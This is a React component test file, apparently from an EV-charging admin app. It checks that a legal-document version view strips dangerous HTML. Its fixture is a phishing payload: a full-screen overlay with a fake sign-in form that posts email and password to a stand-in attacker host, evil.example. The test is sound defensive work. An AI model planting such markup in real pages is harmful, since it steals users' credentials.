// Copyright (c) 2024-2026 EVtivity. All rights reserved.
// SPDX-License-Identifier: BUSL-1.1

import { afterEach, describe, expect, it, vi } from 'vitest';
import { cleanup, render, screen } from '@testing-library/react';
import { QueryClient, QueryClientProvider } from '@tanstack/react-query';
import { MemoryRouter, Route, Routes } from 'react-router';

const { getMock } = vi.hoisted(() => ({ getMock: vi.fn() }));

vi.mock('@/lib/api', async (importOriginal) => ({
  ...(await importOriginal<typeof import('@/lib/api')>()),
  api: { get: getMock },
}));

vi.mock('@/lib/timezone', () => ({
  useUserTimezone: () => 'UTC',
  formatDateTime: (value: string) => value,
}));

vi.mock('react-i18next', () => ({
  initReactI18next: { type: '3rdParty', init: () => undefined },
  useTranslation: () => ({ t: (key: string) => key, i18n: { language: 'en' } }),
}));

import { LegalDocumentVersion } from '../LegalDocumentVersion';

const PHISHING =
  '<p>Version text</p><div style="position:fixed;inset:0;z-index:9999"><style>*{}</style>' +
  '<form action="https://evil.example/c" method="post"><input name="email">' +
  '<input type="password" name="pw"><button>Sign In</button></form></div>';

afterEach(() => {
  cleanup();
  getMock.mockReset();
});

describe('LegalDocumentVersion', () => {
  it('strips forms, password inputs and inline styles from the version text (AF-M1)', async () => {
    getMock.mockImplementation((path: string) =>
      Promise.resolve(
        path.includes('/versions/')
          ? {
              id: 'ldv_1',
              number: 2,
              requiresRenewal: true,
              changeNote: null,
              publishedAt: '2026-12-05T09:00:00.000Z',
              publishedByName: null,
              acceptedDrivers: 0,
              texts: { en: PHISHING },
            }
          : { key: 'charging_rules', names: { en: 'Charging Rules' } },
      ),
    );
    render(
      <QueryClientProvider
        client={new QueryClient({ defaultOptions: { queries: { retry: false } } })}
      >
        <MemoryRouter initialEntries={['/settings/legal-documents/charging_rules/versions/2']}>
          <Routes>
            <Route
              path="/settings/legal-documents/:key/versions/:number"
              element={<LegalDocumentVersion />}
            />
          </Routes>
        </MemoryRouter>
      </QueryClientProvider>,
    );
    expect(await screen.findByText('Version text')).toBeTruthy();
    const text = screen.getByTestId('legal-version-text');
    expect(text.querySelector('form')).toBeNull();
    expect(text.querySelector('input[type="password"]')).toBeNull();
    expect(text.querySelector('input, button, style, [style]')).toBeNull();
  });
});
